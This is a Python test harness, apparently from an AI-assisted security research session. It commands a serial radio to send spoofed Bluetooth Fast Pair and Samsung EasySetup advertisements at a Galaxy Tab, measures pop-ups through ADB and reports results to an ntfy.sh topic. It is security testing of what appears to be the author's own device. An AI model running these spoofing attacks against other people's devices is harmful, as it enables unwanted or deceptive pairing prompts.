#!/usr/bin/env python3
"""Run the proven Android Fast Pair vulnerability suite against the Galaxy Tab (SM-X238U,
One UI 8.5 / Android 16) and report each result over ntfy. Unattended.

Detection (same as the Pixel sweep): count GMS HalfSheetActivity windows on screen + the
"should trigger a half sheet" logcat decisions. Clean reputation per config (force-stop GMS +
Bluetooth revive, which also (re)starts the Fast Pair scanner). Also tries Samsung-native
EasySetup (0x05) and watches for Samsung's own pairing surface. Serial held open the whole run.
"""
import time, subprocess, serial, os, sys

PORT="COM22"
TAB="R5GL556W7ZW"
ADB=r"C:\Users\Timot\AppData\Local\Microsoft\WinGet\Packages\Google.PlatformTools_Microsoft.Winget.Source_8wekyb3d8bbwe\platform-tools\adb.exe"
NTFY="ntfy.sh/gfhb-drones-48c5978f93e6d148"
SS=r"C:\Users\Timot\AppData\Local\Temp\claude\61b590c80dee0748\510c720e-a28a-4ad5-8538-0a011f4c20e0\scratchpad"
WINDOW=45          # seconds per config
POLL=3

# (label, attack, cast, burst, quiet, extra_actioncode_or_0)
CONFIGS=[
    ("FastPair watch-fixed 0x0B continuous", 0x0B, 3, 0, 0),
    ("FastPair earbud-fixed 0x07 continuous", 0x07, 3, 0, 0),
    ("FastPair watch-fixed 0x0B paced 10/10", 0x0B, 3, 10, 10),
    ("Samsung EasySetup 0x05 continuous",     0x05, 1, 0, 0),
]

def ntfy(m,t="Samsung sweep",p=None):
    try:
        a=["curl","-s","-m","15",NTFY,"-H",f"Title: {t}","-d",m]
        if p: a[5:5]=["-H",f"Priority: {p}"]
        subprocess.run(a,stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
    except Exception: pass
def sh(*a): subprocess.run([ADB,"-s",TAB,*a],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
def out(*a): return subprocess.run([ADB,"-s",TAB,*a],stdout=subprocess.PIPE,text=True,errors="replace").stdout
def fr(p):
    b=bytes([0xAA,1,0,0,1,len(p)&0xFF,len(p)>>8])+p;x=0
    for z in b: x^=z
    return b+bytes([x])

def log(s):
    print(s,flush=True)

s=serial.Serial(PORT,115200,timeout=0.3); time.sleep(3.0); s.reset_input_buffer()
def send(frame): s.write(frame); s.flush(); time.sleep(0.3)

ntfy("START: Android Fast Pair vuln suite vs Galaxy Tab (SM-X238U One UI 8.5). 4 configs, ~%d min."%(len(CONFIGS)*2))
results=[]
try:
    for (label,attack,cast,burst,quiet) in CONFIGS:
        log(f"\n=== {label} ===")
        # clean reputation + (re)start scanner
        sh("shell","am","force-stop","com.google.android.gms")
        sh("shell","svc","power","stayon","true")
        sh("shell","input","keyevent","KEYCODE_WAKEUP"); sh("shell","wm","dismiss-keyguard")
        sh("shell","svc","bluetooth","disable"); time.sleep(3); sh("shell","svc","bluetooth","enable"); time.sleep(12)
        sh("logcat","-c")
        # fire
        send(fr(bytes([0x7A,20,cast,0,4,45,burst,quiet,0])))
        send(fr(bytes([0x77,attack])))
        # sample
        maxhs=0; hs_seen=0; sam_seen=0; t0=time.time()
        while time.time()-t0<WINDOW:
            time.sleep(POLL)
            w=out("shell","dumpsys","window","windows")
            hs=w.count("HalfSheetActivity")
            maxhs=max(maxhs,hs); hs_seen+=1 if hs>0 else 0
            if "easysetup" in w.lower() or "SmartThings" in w or "tether" in w.lower(): sam_seen+=1
        # stop + measure logcat
        send(fr(bytes([0x78])))
        lc=out("logcat","-d","-v","brief")
        decisions=lc.lower().count("should trigger a half sheet")
        fp_lines=sum(1 for ln in lc.splitlines() if "fastpair" in ln.lower())
        sam_lines=sum(1 for ln in lc.splitlines() if "findwearable" in ln.lower() or "smartthingsmanager" in ln.lower())
        # screenshot evidence
        try:
            png=os.path.join(SS,"sam_"+label.split()[0].lower()+"_"+str(attack)+".png")
            with open(png,"wb") as f: f.write(subprocess.run([ADB,"-s",TAB,"exec-out","screencap","-p"],stdout=subprocess.PIPE).stdout)
        except Exception: pass
        msg=(f"{label}: halfsheet windows max={maxhs} (seen {hs_seen}/{WINDOW//POLL} polls), "
             f"decisions={decisions}, fastpair-log={fp_lines}, samsung-log={sam_lines}, "
             f"samsung-ui-polls={sam_seen}")
        log(msg); ntfy(msg)
        results.append((label,maxhs,decisions,fp_lines,sam_lines))
finally:
    try: send(fr(bytes([0x78]))); s.close()
    except Exception: pass

any_pop=any(r[1]>0 or r[2]>0 for r in results)
summary="DONE. " + ("Fast Pair POPS on the tab — vulnerable like the Pixel." if any_pop else
         "No Fast Pair half-sheets on the tab (all configs 0). Samsung does not surface Google Fast Pair here; next step = study Samsung's own EasySetup scanner for flaws.")
log("\n"+summary); ntfy(summary, p="high")
